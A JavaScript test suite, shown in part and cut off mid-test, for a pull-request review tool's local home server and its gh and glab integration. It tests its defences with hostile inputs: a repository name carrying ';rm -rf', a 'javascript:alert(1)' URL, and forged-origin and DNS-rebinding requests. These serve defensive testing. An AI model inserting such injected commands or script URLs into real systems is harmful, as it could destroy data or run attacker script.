// The home, the app (`/tranchant` with no review, or `tranchant` in a
// terminal): lib/forge.mjs, which reads the project's pull or merge requests
// with gh or glab; home.mjs, which serves them to the page and hands a pick
// on, to the session that reads its lines or to a terminal it opens; app.mjs
// and cli/tranchant.mjs, the `tranchant` command.
import assert from 'node:assert/strict'
import { spawn } from 'node:child_process'
import { existsSync } from 'node:fs'
import {
  chmod,
  mkdir,
  readdir,
  readFile,
  realpath,
  rm,
  stat,
  utimes,
  writeFile,
} from 'node:fs/promises'
import http from 'node:http'
import os from 'node:os'
import path from 'node:path'
import { setTimeout as sleep } from 'node:timers/promises'
import { before, test } from 'node:test'
import {
  fromGithub,
  fromGitlab,
  pipelineOf,
  rollupOf,
} from '../skills/tranchant/scripts/lib/forge.mjs'
import { pack } from '../.github/scripts/pack.mjs'
import {
  hashOf,
  PLUGIN_ROOT,
  PLUGIN_VERSION,
} from '../skills/tranchant/scripts/lib/project.mjs'
import { claudeLine } from '../skills/tranchant/scripts/lib/terminal.mjs'
import { SCRIPTS, json, run, tempDir } from './helpers.mjs'

const HOME = path.join(SCRIPTS, 'home.mjs')
const APP = path.join(SCRIPTS, 'app.mjs')
const REPOSITORY = new URL('..', import.meta.url).pathname.replace(/\/$/, '')

/** A folder as the command says it: `~` for the user's home. @param {string} dir */
const tilde = (dir) =>
  dir.startsWith(os.homedir() + path.sep) ? `~${dir.slice(os.homedir().length)}` : dir

/** The line a pick's terminal runs: the app's own plugin loaded over any installed. @param {string} dir @param {string} prompt */
const pickLine = (dir, prompt) => claudeLine(dir, { run: prompt, plugin: PLUGIN_ROOT })

let stateDir = ''
let configDir = ''
let page = ''
/** The fakes' folder: each call's arguments in calls.txt, a line each; `logged-out` makes auth status fail, `slow-<tool>` slow, `no-user` the user's login. */
let fakeDir = ''
let gh = ''
let glab = ''
/** A terminal that writes what it was given into terminal.txt; `no-terminal` makes it fail. */
let terminal = ''
/**
 * A `claude` whose folder is FAKE_CLAUDE_DIR (else the fakes'): `--bg` is an
 * unknown option there unless `bg` is in it, `untrusted` refuses the folder;
 * a host started is listed by `agents --json`; each call in claude.txt.
 */
let fakeClaude = ''

/** Asked of kev, the fakes' user. */
const PR = {
  number: 12,
  url: 'https://github.com/shop/web/pull/12',
  title: 'Cart totals',
  author: { login: 'jdoe' },
  headRefName: 'feature/cart',
  headRefOid: '1234567890abcdef1234567890abcdef12345678',
  baseRefName: 'main',
  createdAt: '2026-12-01T10:00:00Z',
  updatedAt: '2026-12-02T10:00:00Z',
  isDraft: false,
  additions: 40,
  deletions: 3,
  changedFiles: 4,
  statusCheckRollup: [{ status: 'COMPLETED', conclusion: 'SUCCESS' }],
  reviewRequests: [{ login: 'kev' }, { name: 'a-team' }],
  assignees: [],
}
/** kev's own. */
const MINE = {
  ...PR,
  number: 14,
  url: 'https://github.com/shop/web/pull/14',
  title: 'Mine',
  author: { login: 'kev' },
  reviewRequests: [],
}
/** Assigned to kev, whose login the forge spells another way. */
const ASSIGNED = {
  ...PR,
  number: 15,
  url: 'https://github.com/shop/web/pull/15',
  title: 'Assigned',
  reviewRequests: [],
  assignees: [{ login: 'Kev' }],
}
/** Nothing to do with kev. */
const OTHER = {
  ...PR,
  number: 16,
  url: 'https://github.com/shop/web/pull/16',
  title: 'Other',
  reviewRequests: [],
}

before(async (t) => {
  stateDir = await tempDir(t)
  configDir = await tempDir(t, 'tranchant-config-')
  page = path.join(await tempDir(t), 'page.js')
  await writeFile(page, "/* tranchant page (test) */ console.log('page')\n")
  fakeDir = await tempDir(t)
  // One fake for both: node, which every test machine has, its answers by argument.
  const fake = (/** @type {string} */ tool) =>
    [
      `#!${process.execPath}`,
      "const { appendFileSync, existsSync } = require('node:fs')",
      'const args = process.argv.slice(2)',
      `const dir = ${JSON.stringify(fakeDir)}`,
      "appendFileSync(dir + '/calls.txt', " +
        `${JSON.stringify(tool)} + ' ' + args.join(' ') + '\\n')`,
      "if (args[0] === 'auth') {",
      `  if (existsSync(dir + '/slow-' + ${JSON.stringify(tool)})) { const end = Date.now() + 3000; while (Date.now() < end); }`,
      "  if (existsSync(dir + '/logged-out')) { console.error('You are not logged into any hosts.'); process.exit(1) }",
      '  process.exit(0)',
      '}',
      "if (args[0] === 'pr') {",
      "  if (existsSync(dir + '/list-fails')) { console.error('HTTP 502: bad gateway'); process.exit(1) }",
      `  console.log(JSON.stringify([${[PR, MINE, ASSIGNED, OTHER].map((one) => JSON.stringify(one)).join(', ')}, { url: 'not a url' }]))`,
      '  process.exit(0)',
      '}',
      // A clone: a repository whose origin is the project, made where it was asked; `clone-fails` refused as SSH refuses a key, `clone-slow` never ending.
      "if (args[0] === 'repo' && args[1] === 'clone') {",
      "  process.stderr.write('Receiving objects:  50% (1/2)\\r')",
      "  if (existsSync(dir + '/clone-fails')) { console.error('git@github.com: Permission denied (publickey).'); console.error('fatal: Could not read from remote repository.'); process.exit(128) }",
      "  if (existsSync(dir + '/clone-slow')) { require('node:fs').mkdirSync(args[3], { recursive: true }); setInterval(() => process.stderr.write('Receiving objects:  60% (3/5)\\r'), 50); return }",
      `  const host = process.env.${tool === 'gh' ? 'GH_HOST' : 'GITLAB_HOST'}`,
      "  const git = (...more) => require('node:child_process').execFileSync('git', more)",
      "  git('init', '-q', '-b', 'main', args[3])",
      "  git('-C', args[3], 'remote', 'add', 'origin', 'https://' + host + '/' + args[2] + '.git')",
      '  process.exit(0)',
      '}',
      "const route = args.at(-1) ?? ''",
      "if (route === 'user' && existsSync(dir + '/no-user')) { console.error('HTTP 401: Bad credentials'); process.exit(1) }",
      `if (route === 'user') { console.log(JSON.stringify(${tool === 'gh' ? "{ login: 'kev' }" : "{ username: 'kev' }"})); process.exit(0) }`,
      'if (/merge_requests\\?/.test(route)) {',
      '  console.log(JSON.stringify([',
      "    { iid: 7, web_url: 'https://gitlab.example.com/shop/web/-/merge_requests/7', title: 'Totals', references: { full: 'shop/web!7' }, author: { username: 'jdoe' }, reviewers: [{ username: 'kev' }], source_branch: 'feature/x', target_branch: 'main', created_at: '2026-12-01T10:00:00Z', updated_at: '2026-12-03T10:00:00Z', draft: true },",
      "    { iid: 8, web_url: 'https://gitlab.example.com/shop/web/-/merge_requests/8', title: 'No details', author: { username: 'kev' }, source_branch: 'feature/y', target_branch: 'main', created_at: '2026-12-02T10:00:00Z' },",
      '  ]))',
      '  process.exit(0)',
      '}',
      "if (/merge_requests\\/7$/.test(route)) { console.log(JSON.stringify({ changes_count: '1000+', head_pipeline: { status: 'running' } })); process.exit(0) }",
      "if (route.startsWith('user/repos?')) {",
      `  console.log(JSON.stringify([${JSON.stringify({ full_name: 'shop/web', html_url: 'https://github.com/shop/web', description: ' The shop ', pushed_at: '2026-12-03T10:00:00Z' })}, ${JSON.stringify({ full_name: 'shop/old', html_url: 'https://github.com/shop/old', archived: true })}, ${JSON.stringify({ full_name: 'shop/x;rm -rf', html_url: 'https://github.com/x' })}]))`,
      '  process.exit(0)',
      '}',
      "if (route.startsWith('projects?')) {",
      "  if (existsSync(dir + '/glab-projects-fail')) { console.error('HTTP 403: insufficient scope'); process.exit(1) }",
      // `glab-projects-pages`: two pages, the first full; `glab-projects-endless`: every page full.
      "  const page = Number(new URLSearchParams(route.slice(route.indexOf('?') + 1)).get('page'))",
      "  const many = (n) => Array.from({ length: n }, (_, i) => ({ path_with_namespace: 'many/p' + page + '-' + i, web_url: 'https://gitlab.com/many/p' + page + '-' + i, last_activity_at: '2026-11-01T10:00:00Z' }))",
      "  if (existsSync(dir + '/glab-projects-endless')) { console.log(JSON.stringify(many(100))); process.exit(0) }",
      "  if (existsSync(dir + '/glab-projects-pages')) { console.log(JSON.stringify(many(page === 1 ? 100 : 1))); process.exit(0) }",
      `  console.log(JSON.stringify([${JSON.stringify({ path_with_namespace: 'team/infra', web_url: 'https://gitlab.com/team/infra', last_activity_at: '2026-12-04T10:00:00Z' })}]))`,
      '  process.exit(0)',
      '}',
      "if (route.startsWith('search/issues?')) {",
      "  const q = new URLSearchParams(route.slice(route.indexOf('?') + 1)).get('q') ?? ''",
      `  const item = (n, title, author) => ({ html_url: 'https://github.com/shop/api/pull/' + n, repository_url: 'https://api.github.com/repos/shop/api', number: n, title, user: { login: author }, created_at: '2026-12-01T10:00:00Z', updated_at: '2026-12-0' + n + 'T10:00:00Z', assignees: [] })`,
      "  const items = q.includes('review-requested:@me') ? [item(3, 'Rate limits', 'jdoe')] : q.includes('assignee:@me') ? [item(3, 'Rate limits', 'jdoe'), item(4, 'Quotas', 'jdoe')] : [item(5, 'My own', 'kev')]",
      '  console.log(JSON.stringify({ total_count: items.length, items }))',
      '  process.exit(0)',
      '}',
      "console.error('404 Not Found'); process.exit(1)",
      '',
    ].join('\n')
  gh = path.join(fakeDir, 'gh')
  glab = path.join(fakeDir, 'glab')
  terminal = path.join(fakeDir, 'terminal')
  await writeFile(gh, fake('gh'))
  await writeFile(glab, fake('glab'))
  await writeFile(
    terminal,
    [
      `#!${process.execPath}`,
      "const { existsSync, writeFileSync } = require('node:fs')",
      `const dir = ${JSON.stringify(fakeDir)}`,
      "if (existsSync(dir + '/no-terminal')) { console.error('Terminal got an error: not allowed'); process.exit(1) }",
      "writeFileSync(dir + '/terminal.txt', JSON.stringify(process.argv.slice(2)))",
      '',
    ].join('\n'),
  )
  fakeClaude = path.join(fakeDir, 'claude')
  await writeFile(
    fakeClaude,
    [
      `#!${process.execPath}`,
      "const { appendFileSync, existsSync, readFileSync, writeFileSync } = require('node:fs')",
      `const dir = process.env.FAKE_CLAUDE_DIR || ${JSON.stringify(fakeDir)}`,
      'const args = process.argv.slice(2)',
      "appendFileSync(dir + '/claude.txt', JSON.stringify({ args, cwd: process.cwd() }) + '\\n')",
      "if (args[0] === 'agents') { console.log(existsSync(dir + '/agents.json') ? readFileSync(dir + '/agents.json', 'utf8') : '[]'); process.exit(0) }",
      "if (args[0] === 'stop') { console.log('stopped ' + args[1]); process.exit(0) }",
      "if (args[0] === '--bg') {",
      "  if (!existsSync(dir + '/bg')) { console.error(\"error: unknown option '--bg'\"); process.exit(1) }",
      "  if (existsSync(dir + '/untrusted')) { console.error('Workspace not trusted. Run `claude` in ' + process.cwd() + ' once and accept the trust prompt, then retry.'); process.exit(1) }",
      "  writeFileSync(dir + '/agents.json', JSON.stringify([{ id: 'abcd1234', sessionId: 'abcd1234-0000-4000-8000-000000000000', kind: 'background', cwd: process.cwd(), state: 'working' }]))",
      "  console.log('backgrounded · abcd1234 · Tranchant host'); process.exit(0)",
      '}',
      'process.exit(1)',
      '',
    ].join('\n'),
  )
  for (const one of [gh, glab, terminal, fakeClaude]) await chmod(one, 0o755)
})

/** The environment every script of these tests runs in: the fakes, and a state and settings of their own. */
const testEnv = () => ({
  TRANCHANT_STATE_DIR: stateDir,
  TRANCHANT_PAGE: page,
  TRANCHANT_GH: gh,
  TRANCHANT_GLAB: glab,
  TRANCHANT_TERMINAL: terminal,
  TRANCHANT_CLAUDE: fakeClaude,
  XDG_CONFIG_HOME: configDir,
})

/**
 * A repository whose origin is `remote`: its toplevel, as the hooks name the project.
 * @param {any} t
 * @param {string} remote
 */
async function repository(t, remote) {
  const dir = await tempDir(t, 'tranchant-repo-')
  for (const args of [
    ['init', '-q', '-b', 'main'],
    ['remote', 'add', 'origin', remote],
  ]) {
    const ran = await run('git', ['-C', dir, ...args])
    assert.equal(ran.code, 0, ran.stderr)
  }
  return (await run('git', ['-C', dir, 'rev-parse', '--show-toplevel'])).stdout.trim()
}

/**
 * Starts home.mjs on `project`, and waits for its first line.
 * @param {any} t
 * @param {string} project
 * @param {{ env?: Record<string, string>, standalone?: boolean }} [options]
 */
async function startHome(t, project, { env = {}, standalone = false } = {}) {
  const child = spawn(
    process.execPath,
    [HOME, '--project', project, ...(standalone ? ['--standalone'] : [])],
    {
      env: { ...process.env, ...testEnv(), ...env },
      stdio: ['ignore', 'pipe', 'inherit'],
    },
  )
  t.after(() => child.kill())
  let output = ''
  child.stdout.on('data', (chunk) => (output += chunk))
  const ended = new Promise((resolve) => child.on('exit', resolve))
  const first = await new Promise((resolve) => {
    const check = () => {
      const line = output.split('\n').find((one) => one.trim())
      if (line && output.includes('\n')) resolve(line)
    }
    child.stdout.on('data', check)
    child.on('exit', () => resolve(output.split('\n')[0] ?? ''))
  })
  const base = /^READY (http:\/\/127\.0\.0\.1:\d+)/.exec(String(first))?.[1] ?? ''
  return {
    first: String(first),
    base,
    ended,
    output: () => output,
    /** @param {string} route @param {{ method?: string, body?: string, headers?: Record<string, string> }} [init] */
    fetch: (route, init) =>
      fetch(`${base}${route}`, {
        ...init,
        headers: {
          'content-type': 'application/json',
          origin: base,
          'x-tranchant': 'home',
          ...init?.headers,
        },
      }),
  }
}

/** Review `id`'s folder under the test's state folder: lib/project.mjs's reviewDir reads the machine's. */
const reviewDir = (/** @type {string} */ project, /** @type {string} */ id) =>
  path.join(stateDir, hashOf(project), 'reviews', id)

/** The project's app record under the test's state folder (lib/apps.mjs's appFile reads the machine's). */
const appRecord = (/** @type {string} */ project) =>
  path.join(stateDir, 'apps', `${hashOf(project)}.json`)

const calls = async () =>
  (await readFile(path.join(fakeDir, 'calls.txt'), 'utf8').catch(() => '')).split('\n')

/** Writes a review of `url` into the project's state, as prepare.mjs would. @param {string} dir @param {object} review */
async function writeReview(dir, review) {
  await mkdir(dir, { recursive: true })
  await writeFile(path.join(dir, 'review.json'), JSON.stringify(review))
}

test('GitHub checks roll up to one state; GitLab pipelines too', () => {
  assert.equal(rollupOf([]), undefined)
  assert.equal(
    rollupOf([{ status: 'COMPLETED', conclusion: 'SUCCESS' }, { state: 'SUCCESS' }]),
    'success',
  )
  assert.equal(
    rollupOf([{ status: 'IN_PROGRESS', conclusion: '' }, { state: 'SUCCESS' }]),
    'running',
  )
  assert.equal(rollupOf([{ status: 'IN_PROGRESS' }, { state: 'FAILURE' }]), 'failed')
  assert.equal(
    rollupOf([{ status: 'COMPLETED', conclusion: 'CANCELLED' }, { state: 'SUCCESS' }]),
    'canceled',
  )
  assert.equal(
    rollupOf([{ status: 'COMPLETED', conclusion: 'SOMETHING_NEW' }]),
    'skipped',
  )
  assert.equal(pipelineOf(undefined), undefined)
  assert.equal(pipelineOf('success'), 'success')
  assert.equal(pipelineOf('waiting_for_resource'), 'running')
  assert.equal(pipelineOf('canceled'), 'canceled')
  assert.equal(pipelineOf('manual'), 'skipped')
})

test('a request is read from what the forge gave, marked for the user, and left out without its url, number or title', () => {
  assert.deepEqual(fromGithub(PR, 'kev'), {
    url: PR.url,
    number: 12,
    title: 'Cart totals',
    author: 'jdoe',
    source: 'feature/cart',
    target: 'main',
    head: PR.headRefOid,
    createdAt: PR.createdAt,
    updatedAt: PR.updatedAt,
    draft: false,
    forMe: 'requested',
    mine: false,
    files: 4,
    additions: 40,
    deletions: 3,
    pipeline: 'success',
  })
  assert.equal(fromGithub(ASSIGNED, 'kev')?.forMe, 'assigned')
  assert.equal(fromGithub(MINE, 'kev')?.mine, true)
  assert.equal(fromGithub(OTHER, 'kev')?.forMe, undefined)
  assert.equal(fromGithub({ ...PR, url: 'javascript:alert(1)' }, 'kev'), undefined)
  assert.equal(fromGithub({ ...PR, number: '12' }, 'kev'), undefined)
  const mr = {
    iid: 7,
    web_url: 'https://gitlab.example.com/shop/web/-/merge_requests/7',
    title: 'Totals',
    author: { username: 'jdoe' },
    assignees: [{ username: 'kev' }],
    source_branch: 'x',
    target_branch: 'main',
    created_at: 'then',
    work_in_progress: true,
  }
  assert.deepEqual(
    fromGitlab(mr, 'kev', {
      changes_count: '1000+',
      head_pipeline: { status: 'failed' },
    }),
    {
      url: mr.web_url,
      number: 7,
      title: 'Totals',
      author: 'jdoe',
      source: 'x',
      target: 'main',
      createdAt: 'then',
      updatedAt: 'then',
      draft: true,
      forMe: 'assigned',
      mine: false,
      files: 1000,
      moreFiles: true,
      pipeline: 'failed',
    },
  )
  assert.equal(fromGitlab({ ...mr, title: '' }, 'kev'), undefined)
})

test('the home says each CLI and the login it lacks, the project’s first, with the command that logs in, and lists nothing', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  await writeFile(path.join(fakeDir, 'logged-out'), '')
  t.after(() => rm(path.join(fakeDir, 'logged-out'), { force: true }))
  const home = await startHome(t, project)
  assert.equal(home.first, `READY ${home.base} home project=${project}`)
  const shell = await home.fetch('/')
  assert.match(await shell.text(), /<div id="root" data-mode="home"><\/div>/)
  assert.match(shell.headers.get('content-security-policy') ?? '', /script-src 'self'/)
  const said = await json(await home.fetch('/api/home'))
  assert.deepEqual(
    {
      forge: said.forge,
      logins: said.logins,
      standalone: said.standalone,
    },
    {
      forge: {
        key: 'github.com/shop/web',
        tool: 'gh',
        host: 'github.com',
        path: 'shop/web',
        web: 'https://github.com/shop/web',
        lists: 'gh pr list --repo github.com/shop/web',
      },
      logins: [
        {
          tool: 'gh',
          host: 'github.com',
          ok: false,
          ran: true,
          said: 'You are not logged into any hosts.',
          command: 'gh auth login',
        },
        {
          tool: 'glab',
          host: 'gitlab.com',
          ok: false,
          ran: true,
          said: 'You are not logged into any hosts.',
          command: 'glab auth login',
        },
      ],
      standalone: false,
    },
  )
  const listed = await home.fetch('/api/home/requests')
  assert.equal(listed.status, 409)
  assert.ok(!(await calls()).some((line) => line.startsWith('gh pr')))
})

test('the home lists every open request with gh in one command, each marked for the user and with its review; a pick of a listed one is printed for the session', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  // A review of PR 12 already there, and a threads' import of it, which is not one.
  const reviewed = reviewDir(project, 'rev-12')
  await writeReview(reviewed, {
    id: 'rev-12',
    status: 'reviewing',
    createdAt: 'yesterday',
    mr: { url: PR.url },
  })
  await writeReview(reviewDir(project, 'comments-abc'), {
    id: 'comments-abc',
    mr: { url: MINE.url },
  })
  const home = await startHome(t, project)
  const said = await json(await home.fetch('/api/home'))
  assert.deepEqual(said.logins, [
    { tool: 'gh', host: 'github.com', ok: true, command: 'gh auth login', who: 'kev' },
    {
      tool: 'glab',
      host: 'gitlab.com',
      ok: true,
      command: 'glab auth login',
    },
  ])
  const listed = await json(await home.fetch('/api/home/requests'))
  assert.equal(listed.tool, 'gh')
  assert.equal(listed.command, 'gh pr list --repo github.com/shop/web')
  assert.ok(!Number.isNaN(Date.parse(listed.listedAt)))
  // The entry with no url is left out.
  assert.deepEqual(
    listed.requests.map((/** @type {any} */ one) => [
      one.number,
      one.forMe,
      one.mine,
      one.review,
    ]),
    [
      [12, 'requested', false, { status: 'reviewing', createdAt: 'yesterday' }],
      [14, undefined, true, undefined],
      [15, 'assigned', false, undefined],
      [16, undefined, false, undefined],
    ],
  )
  const asked = (await calls()).filter((line) => line.startsWith('gh pr list'))
  assert.match(
    asked.at(-1) ?? '',
    /--repo github\.com\/shop\/web --state open --limit 100 --search sort:updated-desc --json .*reviewRequests,assignees$/,
  )

  const pick = (/** @type {object} */ body) =>
    home.fetch('/api/home/pick', { method: 'POST', body: JSON.stringify(body) })
  assert.equal(
    (await pick({ url: 'https://github.com/other/repo/pull/1', action: 'review' }))
      .status,
    400,
  )
  assert.equal((await pick({ url: PR.url, action: 'comments' })).status, 400)
  const opened = await pick({ url: PR.url, action: 'open' })
  assert.equal(opened.status, 202)
  assert.deepEqual(await json(opened), {
    started: 'open',
    via: 'session',
    command: `/tranchant ${reviewed}`,
  })
  assert.equal((await pick({ url: PR.url, action: 'review' })).status, 409)
  assert.equal((await pick({ url: MINE.url, action: 'open' })).status, 404)
  assert.equal((await pick({ url: MINE.url, action: 'comments' })).status, 202)
  assert.equal((await pick({ url: OTHER.url, action: 'review' })).status, 202)
  assert.deepEqual(home.output().trim().split('\n').slice(1), [
    `OPEN ${reviewed}`,
    `COMMENTS ${MINE.url}`,
    `REVIEW ${OTHER.url}`,
  ])
  // A page of another site is refused.
  const evil = await home.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: PR.url, action: 'review' }),
    headers: { origin: 'https://evil.example' },
  })
  assert.equal(evil.status, 403)
  assert.ok(!existsSync(path.join(fakeDir, 'terminal.txt')))
})

test('a request’s panel offers every lens that is on and each group, with what it should spend from the project’s past reviews; a pick carries the group', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const groups = path.join(configDir, 'tranchant', 'groups.json')
  await mkdir(path.dirname(groups), { recursive: true })
  await writeFile(
    groups,
    JSON.stringify({
      version: 1,
      groups: [{ name: 'quick', lenses: [{ scope: 'recipe', name: 'bugs' }] }],
    }),
  )
  t.after(() => rm(groups, { force: true }))
  // A past review whose bugs reviewer read 2 files for 100 tokens: 50 a file.
  const past = reviewDir(project, 'past')
  await writeReview(past, {
    version: 1,
    id: 'past',
    status: 'complete',
    createdAt: '2026-11-01T00:00:00.000Z',
    lenses: [{ name: 'bugs', source: 'tranchant:bugs', hash: 'h1', files: 2 }],
    findings: [],
  })
  await mkdir(path.join(past, 'reviewers'))
  const usage = {
    models: [
      {
        model: 'claude-sonnet-5-5',
        input: 25,
        output: 25,
        cacheRead: 25,
        cacheWrite: 25,
      },
    ],
  }
  await writeFile(
    path.join(past, 'reviewers', 'rv-bugs.jsonl'),
    `${JSON.stringify({ at: 1, kind: 'start', model: 'm', agent: 'rv-bugs' })}\n${JSON.stringify({ at: 2, kind: 'end', state: 'done', agent: 'rv-bugs', usage })}\n`,
  )
  const home = await startHome(t, project)
  const lensesOf = (/** @type {string} */ url) =>
    home.fetch(`/api/home/lenses?url=${encodeURIComponent(url)}`)
  // Not listed yet: refused.
  assert.equal((await lensesOf(PR.url)).status, 400)
  await home.fetch('/api/home/requests')
  const answer = await lensesOf(PR.url)
  assert.equal(answer.status, 200)
  const recipe = [
    'correctness',
    'types',
    'accessibility',
    'performance',
    'security',
    'tests',
    'conventions',
    'bugs',
    'silent-failures',
    'docs',
  ]
  // PR 12 changes 4 files: 50 × 4.
  assert.deepEqual(await json(answer), {
    default: null,
    every: {
      lenses: recipe,
      estimate: {
        tokens: 200,
        reviews: 1,
        missing: recipe.filter((one) => one !== 'bugs'),
      },
    },
    groups: [
      {
        name: 'quick',
        scope: 'global',
        lenses: ['bugs'],
        estimate: { tokens: 200, reviews: 1, missing: [] },
      },
    ],
    files: 4,
    // The target is not fetched in this checkout: said, the lenses read at its HEAD.
    problems: [
      'origin/main is not fetched here: the lenses are read at this checkout’s HEAD, and the review may read others',
    ],
  })

  const pick = (/** @type {object} */ body) =>
    home.fetch('/api/home/pick', { method: 'POST', body: JSON.stringify(body) })
  // A flag, or a group the project has not: refused, nothing printed.
  for (const group of ['--recipe', 'nope', 3])
    assert.equal((await pick({ url: OTHER.url, action: 'review', group })).status, 400)
  const grouped = await pick({ url: OTHER.url, action: 'review', group: 'quick' })
  assert.equal(grouped.status, 202)
  assert.equal(
    (await json(grouped)).command,
    `/tranchant review ${OTHER.url} --group quick`,
  )
  assert.equal(
    (await pick({ url: ASSIGNED.url, action: 'review', group: null })).status,
    202,
  )
  assert.deepEqual(home.output().trim().split('\n').slice(1), [
    `REVIEW ${OTHER.url} --group quick`,
    `REVIEW ${ASSIGNED.url} --no-group`,
  ])
  // Groups that no longer read: their reason, not a wrong group.
  await writeFile(groups, '{ not json')
  const unread = await pick({ url: PR.url, action: 'review', group: 'quick' })
  assert.equal(unread.status, 409)
  assert.match((await json(unread)).error, /^groups: /)
})

test('a list the CLI refuses is said in its words', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  await writeFile(path.join(fakeDir, 'list-fails'), '')
  t.after(() => rm(path.join(fakeDir, 'list-fails'), { force: true }))
  const home = await startHome(t, project)
  const listed = await home.fetch('/api/home/requests')
  assert.equal(listed.status, 502)
  assert.deepEqual(await json(listed), {
    error: 'gh cannot list the pull requests: HTTP 502: bad gateway',
  })
})

test('the home lists with glab in one call, each marked for the user, its size and pipeline asked per merge request', async (t) => {
  const project = await repository(t, 'git@gitlab.example.com:shop/web.git')
  const home = await startHome(t, project)
  const said = await json(await home.fetch('/api/home'))
  assert.equal(said.forge.lists, 'glab api projects/shop/web/merge_requests')
  assert.deepEqual(said.logins, [
    {
      tool: 'glab',
      host: 'gitlab.example.com',
      ok: true,
      command: 'glab auth login --hostname gitlab.example.com',
      who: 'kev',
    },
    { tool: 'gh', host: 'github.com', ok: true, command: 'gh auth login' },
  ])
  const listed = await json(await home.fetch('/api/home/requests'))
  assert.equal(listed.tool, 'glab')
  assert.equal(listed.command, 'glab api projects/shop/web/merge_requests')
  assert.deepEqual(
    listed.requests.map((/** @type {any} */ one) => [
      one.number,
      one.draft,
      one.forMe,
      one.mine,
      one.files,
      one.moreFiles,
      one.pipeline,
      one.updatedAt,
    ]),
    [
      [7, true, 'requested', false, 1000, true, 'running', '2026-12-03T10:00:00Z'],
      [
        8,
        false,
        undefined,
        true,
        undefined,
        undefined,
        undefined,
        '2026-12-02T10:00:00Z',
      ],
    ],
  )
  // !8's details are refused by the fake: listed, without them.
  assert.equal(listed.unsized, 1)
  const asked = (await calls()).filter((line) => line.startsWith('glab api'))
  assert.ok(
    asked.some((line) =>
      line.endsWith(
        '--hostname gitlab.example.com projects/shop%2Fweb/merge_requests?state=opened&order_by=updated_at&per_page=100',
      ),
    ),
    asked.join('\n'),
  )
  assert.ok(asked.some((line) => line.endsWith('--hostname gitlab.example.com user')))
})

test('the home refuses a request with no x-tranchant header, or for another host', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const home = await startHome(t, project)
  // An <img> of another site: no Origin, the right Host, no header.
  const bare = await fetch(`${home.base}/api/home/requests`)
  assert.equal(bare.status, 403)
  // A rebound DNS name: the page's header, another Host.
  const port = new URL(home.base).port
  const rebound = await new Promise((resolve, reject) => {
    const req = http.get(
      {
        host: '127.0.0.1',
        port,
        path: '/api/home',
        headers: { host: `evil.example:${port}`, 'x-tranchant': 'home' },
      },
      (res) => {
        res.resume()
        resolve(res.statusCode)
      },
    )
    req.on('error', reject)
  })
  assert.equal(rebound, 403)
  assert.equal((await fetch(`${home.base}/api/health`)).status, 200)
})

test('the app serves and writes the settings as a review does, only to the page', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const home = await startHome(t, project)
  const file = path.join(configDir, 'tranchant', 'settings.json')
  t.after(() => rm(file, { force: true }))
  // An <img> of another site carries no header: it reads nothing, writes nothing.
  assert.equal((await fetch(`${home.base}/api/settings`)).status, 403)
  assert.equal((await fetch(`${home.base}/api/logins`)).status, 403)
  const asPage = { headers: { 'x-tranchant': 'page' } }
  const read = await json(await home.fetch('/api/settings', asPage))
  assert.equal(read.path, file)
  assert.equal(read.values.theme, 'system')
  assert.deepEqual(read.defaults.maxFixAgents, 3)
  assert.ok(read.lenses.length > 0, 'the recipe’s lenses are counted')
  assert.ok(Array.isArray(read.lensSet.lenses))
  assert.ok(Array.isArray(read.groups.list))
  assert.ok(!read.lensSet.lenses.some((/** @type {any} */ one) => 'hash' in one))
  const put = await home.fetch('/api/settings', {
    ...asPage,
    method: 'PUT',
    body: JSON.stringify({ view: 'list', maxFixAgents: 5 }),
  })
  assert.equal(put.status, 200)
  const written = await json(put)
  assert.deepEqual(written.settings, { view: 'list', maxFixAgents: 5 })
  assert.deepEqual(JSON.parse(await readFile(file, 'utf8')), {
    version: 1,
    view: 'list',
    maxFixAgents: 5,
  })
  const refused = await home.fetch('/api/settings', {
    ...asPage,
    method: 'PUT',
    body: JSON.stringify({ maxFixAgents: 12 }),
  })
  assert.equal(refused.status, 400)
  assert.match((await json(refused)).error, /maxFixAgents: a whole number from 1 to 8/)
  // A file this Tranchant cannot read is never written over.
  await writeFile(file, '{ not json')
  const frozen = await home.fetch('/api/settings', {
    ...asPage,
    method: 'PUT',
    body: JSON.stringify({ view: 'diff' }),
  })
  assert.equal(frozen.status, 409)
  assert.equal(await readFile(file, 'utf8'), '{ not json')
})

test('the logins say each CLI, on the project’s host for its own, who the user is, or how to log in', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const home = await startHome(t, project)
  const asPage = { headers: { 'x-tranchant': 'page' } }
  assert.deepEqual(await json(await home.fetch('/api/logins', asPage)), {
    uses: 'gh',
    logins: [
      { tool: 'glab', host: 'gitlab.com', ok: true, who: 'kev' },
      { tool: 'gh', host: 'github.com', ok: true, who: 'kev' },
    ],
  })
  // Like the other two, an <img> of another site gets nothing.
  assert.equal((await fetch(`${home.base}/api/account`)).status, 403)
  assert.deepEqual(await json(await home.fetch('/api/account', asPage)), {
    username: 'kev',
    tool: 'gh',
  })
  await writeFile(path.join(fakeDir, 'logged-out'), '')
  t.after(() => rm(path.join(fakeDir, 'logged-out'), { force: true }))
  const out = await json(await home.fetch('/api/logins', asPage))
  assert.deepEqual(out.logins[1], {
    tool: 'gh',
    host: 'github.com',
    ok: false,
    ran: true,
    said: 'You are not logged into any hosts.',
    command: 'gh auth login',
  })
})

test('a self-hosted GitLab is asked on its own host, and is the CLI in use; an origin no forge names says why', async (t) => {
  const project = await repository(t, 'git@gitlab.example.com:shop/web.git')
  const home = await startHome(t, project)
  const asPage = { headers: { 'x-tranchant': 'page' } }
  const answer = await json(await home.fetch('/api/logins', asPage))
  assert.equal(answer.uses, 'glab')
  assert.deepEqual(
    answer.logins.map((/** @type {any} */ one) => [one.tool, one.host]),
    [
      ['glab', 'gitlab.example.com'],
      ['gh', 'github.com'],
    ],
  )
  assert.ok((await calls()).includes('glab auth status --hostname gitlab.example.com'))
  const odd = await repository(t, 'git@git.corp.example:shop/web.git')
  const other = await startHome(t, odd)
  const none = await json(await other.fetch('/api/logins', asPage))
  assert.equal(none.uses, null)
  assert.match(none.reason, /git\.corp\.example/)
  assert.deepEqual(
    none.logins.map((/** @type {any} */ one) => one.host),
    ['gitlab.com', 'github.com'],
  )
  // No forge to post to: the account cannot be named, and is not a failure.
